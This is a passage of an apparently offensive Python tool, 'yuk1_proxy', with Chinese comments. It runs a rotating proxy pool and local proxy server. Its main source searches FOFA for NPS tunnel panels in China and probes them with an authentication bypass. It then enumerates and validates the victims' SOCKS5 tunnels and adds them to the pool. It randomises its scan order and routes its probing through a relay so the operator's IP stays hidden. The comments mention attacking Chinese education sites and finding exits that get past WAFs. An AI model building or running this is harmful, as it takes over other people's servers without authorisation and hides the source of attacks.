    """经 fofa_q.py（FOFA 唯一合法通道）拉候选，返回 [(host, ip), ...]。"""
    fq = _fofa_q_path()
    if fq is None:
        print("[fofa] 找不到 fofa_q.py（本工具包不含它，需自备）。两种解法：\n"
              "      ① 设 YUK1_PROXY_FOFA_Q=<fofa_q.py 绝对路径>\n"
              "      ② 用 --skip-fofa 复用已落盘候选（POOL_DIR/nps_fofa_*.json）")
        return []
    rows, seen = [], set()
    for i, (q, force_body) in enumerate(queries):
        out = POOL_DIR / f"nps_fofa_{tag}_{i}.json"
        cmd = [sys.executable, str(fq), q, "--size", str(size), "--out", str(out)]
        if force_body:
            cmd.append("--force-body")
        try:
            env = {**os.environ, "PYTHONIOENCODING": "utf-8"}
            p = subprocess.run(cmd, capture_output=True, text=True, timeout=240,
                               errors="replace", env=env)
            tail = ((p.stdout or "") + (p.stderr or "")).strip().splitlines()[-1:]
            print(f"[fofa] {q[:58]}… → {tail}")
        except Exception as e:
            print(f"[fofa] {q[:58]}… EXC {type(e).__name__}")
            continue
        try:
            d = json.load(open(out, encoding="utf-8"))
        except Exception:
            continue
        for r in d.get("results", []):
            if r and r[0] and r[0] not in seen:
                seen.add(r[0])
                rows.append((r[0], r[1] if len(r) > 1 else ""))
    return rows


def _nps_load_cached(max_age_days=30):
    rows, seen = [], set()
    cutoff = time.time() - max_age_days * 86400
    for f in sorted(POOL_DIR.glob("nps_fofa_*.json")):
        try:
            if f.stat().st_mtime < cutoff:
                continue
            d = json.load(open(f, encoding="utf-8"))
        except Exception:
            continue
        for r in d.get("results", []):
            if r and r[0] and r[0] not in seen:
                seen.add(r[0])
                rows.append((r[0], r[1] if len(r) > 1 else ""))
    return rows


def nps_harvest(fofa_size=3000, probe=200, workers=60, ep_cap=400, keep_all=False,
                skip_fofa=False, via=None):
    """nps 源主流程：FOFA → 绕过探测 → 隧道枚举 → greeting 预筛 → 端到端验证 → 入池。
    via=采集链出口（ip:port / http://ip:port / socks5h://…）：探测/枚举/校验全程经它出网，
    对方访问日志/防火墙只见 via 的 IP；None=直连（暴露本机 IP）。"""
    global SCAN_VIA
    if not NPS_ENABLED:
        print("[nps] 已关闭：设 YUK1_PROXY_ENABLE_NPS=1（或不设，默认开启）后可用。")
        return []
    SCAN_VIA = via
    t0 = time.time()
    cands = _nps_load_cached() if skip_fofa else []
    if skip_fofa:
        print(f"[*] 复用已落盘 FOFA 候选：{len(cands)}")
        if not cands:
            print("[*] 无候选缓存 → 自动走 FOFA 拉取")
    if not cands:
        cands = _fofa_pull([
            ('app="nps" && country="CN"', False),
            ('app="nps" && country="CN" && port="8080"', False),
            ('app="nps" && country="CN" && port="80"', False),
            ('body="loginColumns animated fadeInDown" && country="CN"', True),
        ], fofa_size, time.strftime("%m%d"))
    if not cands:
        print("[!] 无候选，退出")
        return []
    # 轮转取窗：探测位置持久化，多轮运行系统覆盖全部候选（避免每轮都从同一批开头重扫）
    off_file = POOL_DIR / "nps_probe_offset.txt"
    try:
        off = int(off_file.read_text(encoding="utf-8").strip())
    except Exception:
        off = 0
    off %= max(1, len(cands))
    todo = (cands + cands)[off:off + probe]
    random.shuffle(todo)   # 探测顺序随机化（不留顺序扫描特征）
    _write_atomic(off_file, str((off + probe) % len(cands)))
    print(f"[*] 候选 {len(cands)}，本轮探测 {len(todo)}（offset={off}，workers={workers}，"
          f"via={via or '直连'}）")

    hits = []
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        for cand, d in ex.map(_nps_probe_bypass, todo):
            if d is not None:
                hits.append(cand)
                print(f"[HIT] {cand[0]} clients={d.get('total')}", flush=True)
    print(f"[*] 绕过命中: {len(hits)}/{len(todo)}")
    if not hits:
        return []

    all_eps = []
    with cf.ThreadPoolExecutor(max_workers=min(30, len(hits))) as ex:
        for eps in ex.map(_nps_collect, hits):
            all_eps.extend(eps)
    print(f"[*] socks5 端点: {len(all_eps)}（在线客户端 {sum(1 for e in all_eps if e['online'])}）")

    alive = []
    with cf.ThreadPoolExecutor(max_workers=60) as ex:
        for ep, rep in zip(all_eps, ex.map(_nps_greeting, all_eps)):
            if rep is not None:
                alive.append(ep)
    print(f"[*] greeting 通过: {len(alive)}")

    good = []
    with cf.ThreadPoolExecutor(max_workers=40) as ex:
        for res in ex.map(_nps_validate, alive[:ep_cap]):
            if res:
                entry, eip, cc, isp, ep = res
                if keep_all or cc == "CN":
                    good.append(res)
                    print(f"[OK] {entry} 出口={eip} {cc}/{isp}", flush=True)

    entries = [g[0] for g in good]
    if entries:
        eset = set(entries)
        old_nps = [l for l in load_file(NPS_RAW_FILE) if l not in eset]
        _write_atomic(NPS_RAW_FILE, "\n".join(entries + old_nps))
        try:
            meta = json.load(open(NPS_META_FILE, encoding="utf-8"))
        except Exception:
            meta = {}
        for g in good:
            meta[g[0]] = {"egress_ip": g[1], "country": g[2], "isp": g[3], "srv": g[4]["srv"],
                          "port": g[4]["port"], "client_addr": g[4]["addr"],
                          "client_remark": g[4]["remark"], "ts": int(time.time())}
        _write_atomic(NPS_META_FILE, json.dumps(meta, ensure_ascii=False, indent=1))
        for f in (RAW_FILE, CN_RAW_FILE):
            old = [l for l in load_file(f) if l not in eset]
            _write_atomic(f, "\n".join(entries + old))
        print(f"[*] 可用 socks5: {len(entries)}（CN {sum(1 for g in good if g[2] == 'CN')}）"
              f" → {NPS_RAW_FILE.name} 并并入 raw.txt / cn_raw.txt；耗时 {time.time() - t0:.0f}s")
    else:
        print(f"[!] 本轮 0 可用（保留旧 {NPS_RAW_FILE.name}）；耗时 {time.time() - t0:.0f}s")
    print("[!] 出口在对端网络：用前先判归属（nps_meta.json 有客户端备注）；面板可见连接元数据")
    return entries


# ══════════════════════════════════════════════════════════════════
# 本地统一入口（127.0.0.1:10001）
# ══════════════════════════════════════════════════════════════════
def _pool_tiers(entry_port):
    """分层取池：入口 ok 文件在前、通用 ok 在后（各自去重）；优先级不被全局洗牌冲掉。"""
    tiers, seen = [], set()
    for f in (POOL_DIR / f"ok_{entry_port}.txt", OK_FILE):
        if f.exists():
            rows = [p for p in load_file(f) if p not in seen]
            seen.update(rows)
            if rows:
                tiers.append(rows)
    return tiers


def _interleave(tiers):
    """轮转合并多层池：优先层先出，但优先层死条不会占满 max_tries 让兜底层轮不到。"""
    out, i = [], 0
    while True:
        added = False
        for tier in tiers:
            if i < len(tier):
                out.append(tier[i])
                added = True
        if not added:
            return out
        i += 1


def _pool_for(entry_port):
    """按优先级合并取池（入口 ok → 通用 ok；任一文件空了不至于全无货）。"""
    return [p for tier in _pool_tiers(entry_port) for p in tier]


def _open_upstream(host, port, timeout=12):
    """TCP 连上游代理地址。返回 socket 或 None。"""
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.settimeout(30)
        return s
    except Exception:
        return None


def _socks5_handshake(sock, host, port, user=None, pw=None):
    """在已连通 socket 上完成 socks5 握手 + CONNECT（域名交对端解析= socks5h 语义）。成功 True。"""
    try:
        sock.settimeout(15)
        sock.sendall(b"\x05\x02\x00\x02" if user else b"\x05\x01\x00")
        resp = sock.recv(2)
        if len(resp) < 2 or resp[0] != 5:
            return False
        if resp[1] == 2:                       # 服务端要求账密
            if not user:
                return False
            u, p = user.encode(), (pw or "").encode()
            if len(u) > 255 or len(p) > 255:
                return False
            sock.sendall(b"\x01" + bytes([len(u)]) + u + bytes([len(p)]) + p)
            resp = sock.recv(2)
            if len(resp) < 2 or resp[1] != 0:
                return False
        elif resp[1] != 0:
            return False
        hb = str(host).encode("idna")
        if not hb or len(hb) > 255:
            return False
        sock.sendall(b"\x05\x01\x00\x03" + bytes([len(hb)]) + hb + int(port).to_bytes(2, "big"))
        resp = sock.recv(10)
        if len(resp) < 2 or resp[1] != 0:
            return False
        sock.settimeout(30)
        return True
    except Exception:
        return False


def _tunnel_pair(src, dst, bufsize=65536):
    """双向转发两个已连接 socket。"""
    socks = [src, dst]
    while True:
        r, _, x = select.select(socks, [], socks, 60)
        if x or not r:
            break
        for s in r:
            other = dst if s is src else src
            try:
                data = s.recv(bufsize)
            except Exception:
                return
            if not data:
                return
            try:
                other.sendall(data)
            except Exception:
                return


class _ProxyHandler(socketserver.BaseRequestHandler):
    """把客户端请求通过池中代理转发出去；失败自动换下一个重试。"""

    CRLF = chr(13) + chr(10)
    HDR_END = chr(13) + chr(10) + chr(13) + chr(10)

    def handle(self):
        client = self.request
        client.settimeout(30)
        try:
            head = b""
            while self.HDR_END.encode() not in head and len(head) < 65536:
                chunk = client.recv(4096)
                if not chunk:
                    return
                head += chunk
            if not head:
                return
            first_line = head.split(self.CRLF.encode(), 1)[0].decode("latin-1", "ignore")
            parts = first_line.split()
            if len(parts) < 2:
                client.sendall(self._resp(400, b"Bad Request"))
                return

            method, target = parts[0].upper(), parts[1]
            tiers = []
            for tier in _pool_tiers(self.server.entry_port):
                tier = filter_pool(tier)
                random.shuffle(tier)
                tiers.append(tier)
            pool = _interleave(tiers)
            # nps 主源（socks5h://）置前，其余保持轮转顺序
            pool.sort(key=lambda p: 0 if p.startswith("socks5") else 1)
            if not pool:
                # 无可用代理（池空或全在拉黑期）
                _log_direct(target, extra="池为空，")
                self._direct(client, head, method, target)
                return

            tried = 0
            for proxy in pool[: self.server.max_tries]:
                tried += 1
                scheme, p_host, p_port, p_user, p_pw = parse_entry(proxy)
                if not p_host or not p_port:
                    blacklist_add(proxy)
                    continue
                upstream = _open_upstream(p_host, p_port)
                if upstream is None:
                    blacklist_add(proxy)
                    continue
                try:
                    if method == "CONNECT":
                        host, _, port_s = target.rpartition(":")
                        port = int(port_s or 443)
                        if scheme == "socks5":
                            if not _socks5_handshake(upstream, host or target, port, p_user, p_pw):
                                upstream.close()
                                blacklist_add(proxy)
                                continue
                        else:
                            upstream.sendall(("CONNECT " + target + " HTTP/1.1" + self.CRLF
                                              + "Host: " + target + self.HDR_END).encode())
                            resp = upstream.recv(256)
                            if b" 200 " not in resp.split(self.CRLF.encode())[0]:
                                upstream.close()
                                blacklist_add(proxy)
                                continue
                        client.sendall(("HTTP/1.1 200 Connection Established" + self.CRLF
                                        + "X-Yuk1-Egress: proxy" + self.HDR_END).encode())
                        blacklist_clear(proxy)
                        _tunnel_pair(client, upstream)
                        return
                    else:
                        rest = head.split(self.HDR_END.encode(), 1)[1] if self.HDR_END.encode() in head else b""
                        lines = head.split(self.HDR_END.encode(), 1)[0].split(self.CRLF.encode())
                        if scheme == "socks5":
                            # socks5 是透明 TCP 隧道：把绝对形式请求改回 origin-form 直发
                            u = urllib.parse.urlsplit(target)
                            path = (u.path or "/") + (("?" + u.query) if u.query else "")
                            lines = [l for l in lines if not l.lower().startswith(b"proxy-connection")]
                            lines[0] = (method + " " + path + " HTTP/1.1").encode()
                            if not any(l.lower().startswith(b"host:") for l in lines):
                                lines.insert(1, b"Host: " + u.netloc.encode())
                            thost = u.hostname or target
                            tport = u.port or (443 if u.scheme == "https" else 80)
                            if not _socks5_handshake(upstream, thost, tport, p_user, p_pw):
                                upstream.close()
                                blacklist_add(proxy)
                                continue
                        else:
                            lines[0] = (method + " " + target + " HTTP/1.1").encode()
                        # 明文 HTTP 强制短连接：上游不 keep-alive，读完即 EOF 不空等 30s 被误拉黑
                        lines = [l for l in lines if not l.lower().startswith(b"connection:")]
                        lines.append(b"Connection: close")
                        payload = self.CRLF.encode().join(lines) + self.HDR_END.encode() + rest
                        upstream.sendall(payload)
                        while True:
                            data = upstream.recv(65536)
                            if not data:
                                break
                            client.sendall(data)
                        upstream.close()
                        blacklist_clear(proxy)
                        return
                except Exception:
                    try:
                        upstream.close()
                    except Exception:
                        pass
                    blacklist_add(proxy)
                    continue
            # 池内全挂
            _log_direct(target, extra=f"{tried} 个代理全挂，")
            self._direct(client, head, method, target)
        except Exception:
            pass

    def _direct(self, client, head, method, target):
        """直连兜底：池空/全挂时保证请求仍能出去（不换 IP，但至少可用）。
        YUK1_PROXY_ALLOW_DIRECT=0 时禁用：直接回 502，宁可失败也不漏本机 IP。
        CONNECT 响应带 X-Yuk1-Egress: direct，调用方可据此确认「这次没走代理」。"""
        if not ALLOW_DIRECT:
            try:
                client.sendall(self._resp(502, b"Bad Gateway",
                                          extra=b"X-Yuk1-Egress: none\r\n"
                                                b"X-Pool-Error: direct fallback disabled"))
            except Exception:
                pass
            return
        try:
            import urllib.parse as _up
            m = method if isinstance(method, str) else method.decode()
            if m.upper() == "CONNECT":
                host, _, port = target.rpartition(":")
                up = socket.create_connection((host, int(port or 443)), timeout=15)
                up.settimeout(30)
                client.sendall(("HTTP/1.1 200 Connection Established" + self.CRLF
                                + "X-Yuk1-Egress: direct" + self.HDR_END).encode())
                _tunnel_pair(client, up)
                return
            else:
                u = _up.urlsplit(target)
                port = u.port or (443 if u.scheme == "https" else 80)
                up = socket.create_connection((u.hostname, port), timeout=15)
                up.settimeout(30)
                rest = head.split(self.HDR_END.encode(), 1)[1] if self.HDR_END.encode() in head else b""
                lines = head.split(self.HDR_END.encode(), 1)[0].split(self.CRLF.encode())
                lines = [l for l in lines if not l.lower().startswith(b"proxy-connection")]
                payload = self.CRLF.encode().join(lines) + self.HDR_END.encode() + rest
                up.sendall(payload)
                while True:
                    data = up.recv(65536)
                    if not data:
                        break
                    client.sendall(data)
                up.close()
        except Exception:
            try:
                client.sendall(self._resp(502, b"Bad Gateway",
                                          extra=b"X-Pool-Error: direct fallback failed"))
            except Exception:
                pass

    @classmethod
    def _resp(cls, code, reason, extra=b""):
        return (("HTTP/1.1 " + str(code) + " " + reason.decode() + cls.CRLF).encode()
                + extra + cls.HDR_END.encode() + cls.HDR_END.encode())

    def log_message(self, *a):
        pass


class ThreadedProxyServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def _raw_http_via(via, entry, url, timeout=12):
    """经 via（可空）→ entry（http/socks5 代理）→ url（仅 http）取响应字节；失败 None。
    池子巡检/校验的通用管道：不给对方留本机 IP。"""
    u = urllib.parse.urlsplit(url)
    if u.scheme != "http" or not u.hostname:
        return None
    host, port = u.hostname, u.port or 80
    path = (u.path or "/") + (("?" + u.query) if u.query else "")
    scheme, e_host, e_port, e_user, e_pw = parse_entry(entry)
    if not e_host or not e_port:
        return None
    if via:
        s = _via_socket(via, e_host, e_port, timeout=timeout)
    else:
        try:
            s = socket.create_connection((e_host, e_port), timeout=8)
        except Exception:
            s = None
    if s is None:
        return None
    try:
        s.settimeout(15)
        ua = random.choice(UA_POOL)
        if scheme == "socks5":
            if not _socks5_handshake(s, host, port, e_user, e_pw):
                return None
            req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
                   f"User-Agent: {ua}\r\nConnection: close\r\n\r\n").encode()
        else:
            req = (f"GET {url} HTTP/1.1\r\nHost: {u.netloc}\r\n"
                   f"User-Agent: {ua}\r\nConnection: close\r\n\r\n").encode()
        s.sendall(req)
        buf = b""
        while len(buf) < 65536:
            try:
                d = s.recv(8192)
            except Exception:
                break
            if not d:
                break
            buf += d
        return buf or None
    except Exception:
        return None
    finally:
        try:
            s.close()
        except Exception:
            pass


def _http_status(buf):
    try:
        return int(buf.split(b"\r\n", 1)[0].split()[1])
    except Exception:
        return None


def _watch_once(entry_port, watch_url, timeout=6, workers=20, via=None):
    """复验当前池条目并重写来源文件（死条剔除、存活解禁）；存活不足 3 条时
    从 nps 源候选（nps_raw.txt）复验补池——对端 npc 重新上线后自动回归。
    via 设置时条目经 via 复验（http CONNECT / socks5），不给对方留本机 IP。
    返回 (检查数, 存活数)。"""
    pf = None
    for f in (POOL_DIR / f"ok_{entry_port}.txt", OK_FILE):
        if f.exists():
            pf = f
            break
    if pf is None:
        return 0, 0
    fallback_warned = []

    def _ok(p):
        if via:
            buf = _raw_http_via(via, p, watch_url)
            st = _http_status(buf) if buf else None
            if st is not None:
                return st < 500
            if not fallback_warned:
                fallback_warned.append(1)
                print(f"[watch] via 不可用，跳过本轮（不回退直连、不露本机 IP）: {p}",
                      file=sys.stderr, flush=True)
            return False
        return check_one(p, watch_url, timeout, False) is not None

    rows = load_file(pf)
    alive = []
    if rows:
        with cf.ThreadPoolExecutor(max_workers=workers) as ex:
            for p, ok in zip(rows, ex.map(_ok, rows)):
                if ok:
                    alive.append(p)
    for p in alive:
        blacklist_clear(p)
    if len(alive) < 3:
        cand = [p for p in load_file(NPS_RAW_FILE) if p not in set(alive)]
        if cand:
            cand = cand[:25]
            with cf.ThreadPoolExecutor(max_workers=workers) as ex:
                for p, ok in zip(cand, ex.map(_ok, cand)):
                    if ok:
                        alive.append(p)
                        blacklist_clear(p)
    if alive != rows:
        _write_atomic(pf, "\n".join(alive))
    return len(rows), len(alive)


def serve(port=LOCAL_PORT, entry_port=10001, max_tries=6, block=True, watch=120, watch_url=WATCH_URL,
          auto_harvest=0, auto_via=None):
    """起本地统一入口。entry_port 决定优先用哪个 ok 池（默认 10001）；
    watch>0 内置存活巡检（默认 120s）；auto_harvest>0 时池子见底自动补采（经 auto_via 出网）。"""
    srv = ThreadedProxyServer((LOCAL_HOST, port), _ProxyHandler)
    srv.entry_port = entry_port
    srv.max_tries = max_tries
    pool = _pool_for(entry_port)
    paid = load_file(PAID_FILE)
    print(f"[*] 统一出口入口已启动:  http://{LOCAL_HOST}:{port}", flush=True)
    print(f"    用法:  curl -x http://{LOCAL_HOST}:{port} <目标URL>", flush=True)
    print(f"    上游池: {len(pool)} 个活代理（其中付费 {len(paid)} 个），失败自动轮转", flush=True)
    print(f"    存活巡检: {'每 %ds 复验池条目' % watch if watch > 0 else '关闭'}"
          f"（via={auto_via or '直连'}）；使用期失败拉黑 {BLACK_TTL}s", flush=True)
    print(f"    直连兜底: {'开（池空/全挂时用本机 IP，响应带 X-Yuk1-Egress: direct）' if ALLOW_DIRECT else '关（池空即返回 502，不漏本机 IP）'}"
          f"  [YUK1_PROXY_ALLOW_DIRECT={'1' if ALLOW_DIRECT else '0'}]", flush=True)
    if auto_harvest > 0:
        print(f"    自动补采: 存活<3 时跑 nps 采集 {auto_harvest} 台", flush=True)
    if not pool:
        print("[!] 池为空——先跑 check 验证："
              f"  python yuk1_proxy.py check https://<轻量目标>/", flush=True)
    if watch > 0:
        def _loop():
            while True:
                time.sleep(watch)
                try:
                    b, a = _watch_once(entry_port, watch_url, via=auto_via)
                    if b:
                        print(f"[watch] 巡检 {b} -> {a} 活", flush=True)
                    if a < 3 and auto_harvest > 0:
                        print(f"[watch] 池子见底（{a} 活），自动补采 {auto_harvest} 台"
                              f"（via={auto_via or '直连'}）...", flush=True)
                        nps_harvest(probe=auto_harvest, skip_fofa=True, via=auto_via)
                        b2, a2 = _watch_once(entry_port, watch_url, via=auto_via)
                        print(f"[watch] 补采后 {b2} -> {a2} 活", flush=True)
                except Exception as e:
                    print(f"[watch] err {type(e).__name__}", flush=True)
        threading.Thread(target=_loop, daemon=True).start()
    if not block:
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        return srv
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] 入口已停止")
        srv.shutdown()


# ══════════════════════════════════════════════════════════════════
# 直连出枪 / 诊断
# ══════════════════════════════════════════════════════════════════
def shoot(url, method, data, headers, rows=8, pool_file=None):
    """不经 serve，直接从池里轮转出枪（调试用）。"""
    pool = filter_pool(load_file(pool_file) if pool_file else load_ok())
    if not pool:
        print("[!] 池为空或全在拉黑期，先跑 check")
        return None
    random.shuffle(pool)
    hdrs = {"User-Agent": UA}
    for h in headers or []:
        k, _, v = h.partition(":")
        hdrs[k.strip()] = v.strip()
    for p in pool[:rows]:
        try:
            t0 = time.time()
            s = _session()
            s.proxies.update(entry_to_proxies(p))
            r = s.request(method, url, data=data, headers=hdrs, timeout=(4, 12))
            print(f"[{p}] {r.status_code} {len(r.content)}B {time.time()-t0:.1f}s")
            print("---- body head ----")
            print(r.text[:800])
            return r
        except Exception as e:
            blacklist_add(p)
            print(f"[{p}] {type(e).__name__}", flush=True)
    print("[-] all tried proxies failed; re-run check")
    return None


def load_ok():
    return load_file(OK_FILE)


def doctor(url="https://ip-api.com/json/?lang=zh-CN"):
    """一键诊断：本机出口归属 + 池子规模 + 入口状态 + 可选源可用性。"""
    print("=" * 60)
    print(f"yuk1_proxy v{__version__}")
    print("[1] 本机直连出口")
    try:
        r = _session().get("http://ip-api.com/json/?lang=zh-CN", timeout=8)
        d = r.json()
        print(f"    IP: {d.get('query')}")
        print(f"    归属: {d.get('country')} {d.get('regionName')} {d.get('city')}")
        print(f"    ISP: {d.get('isp')} / {d.get('org')}")
        cn = d.get("countryCode") == "CN"
        print(f"    国内出口: {'✅ 是（打 edu 最优，无需代理）' if cn else '⚠ 否（edu 站可能 RST）'}")
    except Exception as e:
        print(f"    查询失败: {type(e).__name__}")
    print("[2] 代理池")
    paid = load_file(PAID_FILE)
    print(f"    付费代理(paid.txt): {len(paid)} 个" + (" ← 打 edu 用这个" if paid else " ⚠ 未配置"))
    print(f"    已验活(ok.txt):     {len(load_ok())} 个")
    print(f"    已验活中国(cn_ok):  {len(load_file(CN_OK_FILE))} 个")
    print(f"    原始池(raw.txt):    {len(load_file(RAW_FILE))} 个")
    print(f"    nps源(nps_raw.txt): {len(load_file(NPS_RAW_FILE))} 个 socks5")
    print("[3] 入口")
    try:
        s = socket.create_connection((LOCAL_HOST, LOCAL_PORT), timeout=2)
        s.close()
        print(f"    ✅ {LOCAL_HOST}:{LOCAL_PORT} 正在监听")
    except Exception:
        print(f"    ⚠ {LOCAL_HOST}:{LOCAL_PORT} 未启动"
              f"（python yuk1_proxy.py serve --port {LOCAL_PORT}）")
    print(f"    直连兜底: {'开（池空时用本机 IP）' if ALLOW_DIRECT else '关（池空返回 502）'}"
          f"  [YUK1_PROXY_ALLOW_DIRECT={'1' if ALLOW_DIRECT else '0'}]")
    print("[4] 可选源")
    up = upstream_proxy()
    print(f"    本地上游代理: {up or '未探测到'}"
          f"{'' if up else '（GitHub 类源将按直连尝试；要启用设 YUK1_PROXY_UPSTREAM）'}")
    fq = _fofa_q_path()
    print(f"    nps 源（主源）: {'已启用' if NPS_ENABLED else '已关闭（设 YUK1_PROXY_ENABLE_NPS=1 开启）'}"
          f"；fofa_q.py: {'✅ ' + str(fq) if fq else '❌ 未找到（nps 源不可用，设 YUK1_PROXY_FOFA_Q 指向它）'}")
    print("=" * 60)


def main():
    ap = argparse.ArgumentParser(description="代理池 + 本地统一出口入口 127.0.0.1:10001")
    ap.add_argument("--version", action="version", version=f"yuk1_proxy {__version__}")
    sub = ap.add_subparsers(dest="cmd", required=True)

    sv = sub.add_parser("serve", help="起本地统一出口入口（推荐）")
    sv.add_argument("--port", type=int, default=LOCAL_PORT)
    sv.add_argument("--entry-port", type=int, default=10001, help="用哪个 ok 池（10001=默认）")
    sv.add_argument("--tries", type=int, default=6, help="单请求最多试几个上游代理")
    sv.add_argument("--watch", type=int, default=120, help="存活巡检间隔秒（0=关闭，默认120）")
    sv.add_argument("--watch-url", default=WATCH_URL, help="巡检用轻量 URL")
    sv.add_argument("--auto-harvest", type=int, default=0, help="池子见底自动补采的探测台数（0=关）")
    sv.add_argument("--auto-via", default=None, help="巡检/自动补采的出口（ip:port / socks5h://…，不留本机 IP）")

    fe = sub.add_parser("fetch", help="拉源落盘")
    fe.add_argument("--cn", action="store_true", help="只拉并过滤中国源")

    ck = sub.add_parser("check", help="对目标验证代理")
    ck.add_argument("url")
    ck.add_argument("--limit", type=int, default=40)
    ck.add_argument("--timeout", type=int, default=6)
    ck.add_argument("--workers", type=int, default=30)
    ck.add_argument("--cn-only", action="store_true", help="只要中国出口（打国内 edu 用）")
    ck.add_argument("--waf", action="store_true", help="把 WAF 拦截页（403/429/验证码页等）视为验活失败（找真能打该目标的出口）")
    ck.add_argument("--port", type=int, default=10001, help="同时写 ok_{port}.txt 供 serve 用")

    ge = sub.add_parser("get", help="不经 serve 直接轮转出枪")
    ge.add_argument("url")
    ge.add_argument("-X", dest="method", default="GET")
    ge.add_argument("-d", dest="data")
    ge.add_argument("-H", dest="headers", action="append")
    ge.add_argument("--rows", type=int, default=8)

    sub.add_parser("doctor", help="诊断出口归属与池子状态")

    np = sub.add_parser("nps", help="nps 源：鉴权绕过采集 socks5 隧道并验证入池")
    np.add_argument("--fofa-size", type=int, default=10000)
    np.add_argument("--probe", type=int, default=500, help="本轮探测的候选主机数")
    np.add_argument("--workers", type=int, default=60)
    np.add_argument("--ep-cap", type=int, default=400, help="端到端验证上限")
    np.add_argument("--all", action="store_true", help="保留非 CN 出口（默认只收 CN）")
    np.add_argument("--skip-fofa", action="store_true", help="跳过 FOFA 拉取，复用已落盘候选")
    np.add_argument("--via", default=None,
                    help="采集链出口（ip:port / http://ip:port / socks5h://…）：扫描流量经它出网，不留本机 IP")

    a = ap.parse_args()
    if a.cmd == "serve":
        serve(a.port, a.entry_port, a.tries, True, a.watch, a.watch_url, a.auto_harvest, a.auto_via)
    elif a.cmd == "fetch":
        fetch_sources(cn_only=a.cn)
    elif a.cmd == "check":
        ok = check(a.url, a.limit, a.timeout, a.workers, a.cn_only, waf=a.waf)
        if a.port and ok:
            _write_atomic(POOL_DIR / f"ok_{a.port}.txt", "\n".join(ok))
            print(f"[*] 已写 ok_{a.port}.txt（serve --entry-port {a.port} 用）")
    elif a.cmd == "get":
        shoot(a.url, a.method, a.data, a.headers, a.rows)
    elif a.cmd == "doctor":
        doctor()
    elif a.cmd == "nps":
        nps_harvest(a.fofa_size, a.probe, a.workers, a.ep_cap, a.all, a.skip_fofa, a.via)


if __name__ == "__main__":
    main()